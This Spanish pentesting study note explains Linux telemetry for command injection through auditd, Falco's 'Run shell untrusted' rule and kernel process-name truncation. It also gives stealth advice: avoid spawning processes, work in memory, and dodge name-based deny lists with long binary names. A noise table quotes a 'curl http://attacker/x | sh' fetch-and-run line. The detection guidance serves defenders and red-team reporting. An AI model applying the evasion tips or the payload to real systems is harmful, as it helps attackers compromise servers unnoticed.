---
tags:
  - Web/Red-Team
  - Pentesting/Post-Explotacion
  - Command-Injection
  - Tipo/Deteccion
Descripción: "Qué ve el defensor en Linux cuando un servidor web lanza una shell: auditd, Falco y el límite de 15 caracteres del kernel que condiciona media detección"
Fecha de actualización: 2026-12-27
Nota previa: "[[12 - Command injection en Windows]]"
Nota siguiente: "[[14 - Playbook de Command Injection]]"
Area: "[[Command Injection.base|Command Injection]]"
---

[[12 - Command injection en Windows|La nota 12]] cubre la telemetría de Windows, que es rica y muy delatora. En Linux la situación es la inversa y conviene no confundirla con "no hay telemetría": <mark style="background: #ADCCFFA6;">lo que ve el defensor depende por completo de si alguien instaló algo, porque el sistema base no registra la creación de procesos</mark>. Pero cuando ese algo está instalado, la señal es durísima.

# El hecho de partida: Linux no audita `execve` de serie

Ni `auditd` con reglas de `execve`, ni Falco, ni eBPF vienen activados por defecto en ninguna distribución mayoritaria. Un `; id` en un servidor Debian recién instalado no deja **ninguna** huella de ejecución. De ahí dos consecuencias prácticas:

| Lo que *no* registra el sistema base | Lo que *sí* queda, siempre |
| - | - |
| La creación de procesos | El log de acceso del servidor web (si el `payload` va por GET) |
| La línea de comandos ejecutada | El log de errores de la aplicación |
| Lecturas de ficheros | Conexiones salientes, si hay proxy o firewall con log |
| `~/.bash_history` (una shell no interactiva **no** lo escribe) | Ficheros creados en disco, con su `mtime` |

> [!warning]+ `.bash_history` no es la prueba que mucha gente cree
> Bash solo escribe el historial en shells **interactivas**, y una shell de command injection no lo es. <mark style="background: #FF5582A6;">Nada de lo que ejecutes por `; cmd` aparece en `.bash_history`</mark> — ni para ti ni para el forense. Lo que sí deja rastro imborrable es cualquier **fichero** que escribas: una web shell tiene `mtime`, dueño y contexto SELinux, y es el artefacto que cierra una investigación.

# Capa 1 · auditd — el estándar cuando hay cumplimiento normativo

El subsistema de auditoría del kernel sí puede registrar cada `execve` con su `argv` completo. La regla es una sola línea, y aparece en cualquier *baseline* de PCI-DSS o CIS:

```shell-session
# auditctl -a always,exit -F arch=b64 -S execve -k exec_audit
# auditctl -a always,exit -F arch=b32 -S execve -k exec_audit
```

```shell-session
$ ausearch -k exec_audit -i | tail -20
```

| Pieza | Qué significa |
| - | - |
| `-a always,exit` | `always` = *"always fill it in at syscall entry time, and always write out a record at syscall exit time"*; `exit` = la lista que se evalúa al salir del syscall |
| `-F arch=b64` | <mark style="background: #FFB8EBA6;">Debe ir **antes** de `-S`</mark>: `auditctl` lo necesita para saber qué tabla de números de syscall usar |
| Dos reglas, b32 y b64 | Sin la directiva de arquitectura una regla aplica a ambas, pero con `arch` explícito hacen falta las dos |
| `-k` | La clave de búsqueda, hasta **31 bytes** |

Los registros van a `/var/log/audit/audit.log` por defecto. <mark style="background: #8000E1A6;">Con `log_format = enriched` el demonio resuelve además uid, gid, syscall y direcciones de socket</mark>, así que el defensor no ve `uid=33` sino `www-data` — la diferencia entre un log que alguien lee y uno que nadie interpreta.

> [!important]+ Lo que delata no es el comando, es el padre
> En la práctica el analista no busca `id` ni `whoami`: busca <mark style="background: #FF5582A6;">un `execve` cuyo proceso padre sea `nginx`, `apache2`, `php-fpm`, `node` o `python`</mark>. Ese árbol no existe en la operación normal de una aplicación web, y es la consulta que cuesta un `ausearch` y caza el 100 % de las command injections, con independencia de lo ofuscado que esté el `payload`. Ninguna de las técnicas de las notas `04`-`08` cambia el hecho de que `php-fpm` acaba de ser el padre de un proceso.

# Capa 2 · Falco — la detección conductual

[Falco](https://falco.org/) es el motor de reglas de runtime más extendido, sobre todo en Kubernetes. Lo relevante aquí es **qué regla concreta se dispara**, y la respuesta corrige varias afirmaciones muy repetidas.

> [!warning]+ Dos reglas que todo el mundo cita y que no existen
> En el ruleset oficial (`falcosecurity/rules`, `falco_rules.yaml`) <mark style="background: #FF5582A6;">**no hay** ninguna regla llamada `Web Server Spawned Shell` ni `Reverse Shell from Web Server`</mark>, pese a que aparecen en multitud de resúmenes y artículos. Verificado sobre el YAML completo. La que de verdad cubre el caso es otra, y su perfil importa.

La regla real es **`Run shell untrusted`**:

| Campo | Valor (verbatim del ruleset) |
| - | - |
| Nombre | `Run shell untrusted` |
| Salida | `Shell spawned by untrusted binary \| parent_exe=… pcmdline=… gparent=… ggparent=…` |
| Prioridad | <mark style="background: #FFB8EBA6;">`NOTICE`</mark> — no `CRITICAL` |
| Tags | `[maturity_stable, host, container, process, shell, mitre_execution, T1059.004]` |
| Disparador | `spawned_process and shell_procs and proc.pname exists and protected_shell_spawner` |
| Cobertura web | `http_server_binaries` está dentro de `protected_shell_spawning_binaries` |

Su propia descripción admite las dos cosas que definen cómo se comporta en producción: *"This rule can be noisier, as you can see in the exhaustive existing tuning"* y, a la vez, *"given it is very behavior-driven and broad, it is universally relevant to catch general Remote Code Execution (RCE)"*.

> [!important]+ Qué significa eso para una operación
> <mark style="background: #8000E1A6;">La detección que te caza es genérica, está en prioridad `NOTICE` y arrastra una lista de exclusiones de treinta líneas</mark>. Traducido: la alerta **existe** y es conductual —no la evades ofuscando el comando—, pero vive en el nivel de prioridad que más se ahoga en un SOC saturado, y muchos equipos la han silenciado precisamente por ruidosa. No es una invitación a confiarse: es la razón por la que a veces una RCE evidente no genera respuesta durante días, y por la que, en el informe, recomendar **subir esa regla de prioridad** vale más que una lista de `payloads`.

Y la regla que **no** se dispara, que es tan útil de saber como la anterior:

```yaml
- rule: Terminal shell in container
  condition: spawned_process and container and shell_procs and proc.tty != 0 and container_entrypoint
  priority: NOTICE
```

<mark style="background: #FFB86CA6;">`proc.tty != 0` exige un terminal asociado, y una shell de command injection no tiene TTY</mark>. Esta regla cubre el `kubectl exec` de un humano, no una RCE desde la web. Confundirlas lleva a asumir cobertura que no existe — error del lado defensivo, y oportunidad del ofensivo.

## El límite de 15 caracteres del kernel

Un detalle que explica una rareza del propio ruleset de Falco y que tiene consecuencia operativa:

```yaml
- list: http_server_binaries
  items: [nginx, httpd, httpd-foregroun, lighttpd, apache, apache2]
```

`httpd-foregroun` no es una errata: <mark style="background: #ADCCFFA6;">el campo `comm` del kernel mide `TASK_COMM_LEN` = 16 bytes incluido el terminador, así que el nombre de proceso se **trunca a 15 caracteres**</mark>. Falco tiene que listar la forma truncada porque es lo único que el kernel le entrega.

> [!important]+ La consecuencia, en los dos sentidos
> Cualquier detección construida sobre `proc.name` —en Falco, en auditd o en una regla de SIEM— compara **15 caracteres**. Un binario cuyo nombre sea más largo que eso colisiona con otro que comparta el prefijo, y una lista de denegación por nombre de proceso se puede esquivar copiando el binario a un nombre largo con prefijo benigno. <mark style="background: #FF5582A6;">Por eso las reglas serias se apoyan en `proc.exepath`, no en `proc.name`</mark> — y por eso la descripción de `Run shell untrusted` recomienda explícitamente *"rely more on proc.exe to define Java applications"*. Si auditas reglas de detección de un cliente, buscar comparaciones por `proc.name` es un hallazgo real.

# Capa 3 · eBPF y los EDR de Linux

Los EDR modernos para Linux (CrowdStrike, SentinelOne, Microsoft Defender para Linux, Sysmon for Linux, Tetragon) se apoyan en eBPF o en el módulo kernel, y capturan **lo mismo que auditd pero con contexto**: árbol de procesos completo, hashes de los binarios, conexiones de red correlacionadas con el proceso que las abre.

| Señal | Lo que ve |
| - | - |
| Árbol de procesos | <mark style="background: #FF5582A6;">`nginx → sh → curl` es el patrón que todos buscan</mark> |
| `execve` con `argv` | El `payload` entero, ofuscado o no |
| Conexión saliente | Desde un proceso que nunca la hace (Sysmon for Linux **EID 3**) |
| Ficheros escritos | Una web shell con `mtime` y hash |
| Shell sin TTY | Señal por sí misma: los humanos tienen terminal |

# Perfil de ruido, de menos a más

| Técnica | Rastro en Linux |
| - | - |
| `builtins` puros de la shell (`$(<fichero)`, expansión de variables) | <mark style="background: #FFB86CA6;">Ninguno</mark>: no hay `execve` que registrar |
| `; id`, `; whoami` | Un `execve` con padre anómalo → cazado por auditd y por Falco |
| `base64 -d \| bash` | Lo anterior **más** una firma dedicada de "comando codificado" |
| `curl http://attacker/x \| sh` | `execve` + conexión saliente + proceso sin TTY: tres señales a la vez |
| Escribir una web shell | Artefacto en disco permanente, con `mtime` y hash |
| Shell inversa | <mark style="background: #FF5582A6;">Lo máximo</mark>: proceso, red y a menudo una alerta de proxy |

<mark style="background: #8000E1A6;">Se confirma la inversión que ya señala [[07 - Ofuscación avanzada de comandos|la nota 07]]</mark>: la técnica más sofisticada es la más ruidosa, y la más primitiva —no crear ningún proceso— es la invisible, porque toda esta telemetría se construye sobre `execve`.

# Criterio operativo

1. **Comprueba si hay telemetría antes de asumir que no la hay.** `ls /var/log/audit/`, `auditctl -l`, un proceso `falco` o `sysmond` en la lista: si la primera ejecución te deja ver el sistema, mira eso antes de nada.
2. **El padre es lo que te delata, no el comando.** Ninguna evasión de las notas `04`-`08` cambia que `php-fpm` sea el padre. Si necesitas sigilo, el objetivo es **no crear procesos**, no disfrazarlos.
3. **Evita crear ficheros** si puedes operar en memoria: el fichero es el único artefacto que sobrevive a todo.
4. **Cuenta las conexiones salientes.** Es la señal que correlaciona tu actividad con tu infraestructura.
5. **En el informe, incluye la detección.** *"La regla `Run shell untrusted` de Falco cubre esto en prioridad `NOTICE`; súbela y alerta sobre cualquier `execve` cuyo padre esté en `http_server_binaries`"* es accionable, concreto y vale más para el cliente que el `payload`.

El procedimiento completo: [[14 - Playbook de Command Injection]].

> [!info]+ Fuentes
> Reglas, prioridades y listas verificadas sobre [`falcosecurity/rules` — `falco_rules.yaml`](https://github.com/falcosecurity/rules/blob/main/rules/falco_rules.yaml) (`required_engine_version: 0.57.0`), consultado 2026-12-27 · sintaxis de reglas: [`auditctl(8)`](https://man7.org/linux/man-pages/man8/auditctl.8.html) · ruta y formato del log: [`auditd.conf(5)`](https://man7.org/linux/man-pages/man5/auditd.conf.5.html) · [Sysmon for Linux](https://github.com/Sysinternals/SysmonForLinux) · [`CWE-78`](https://cwe.mitre.org/data/definitions/78.html) · MITRE ATT&CK [T1059.004](https://attack.mitre.org/techniques/T1059/004/).
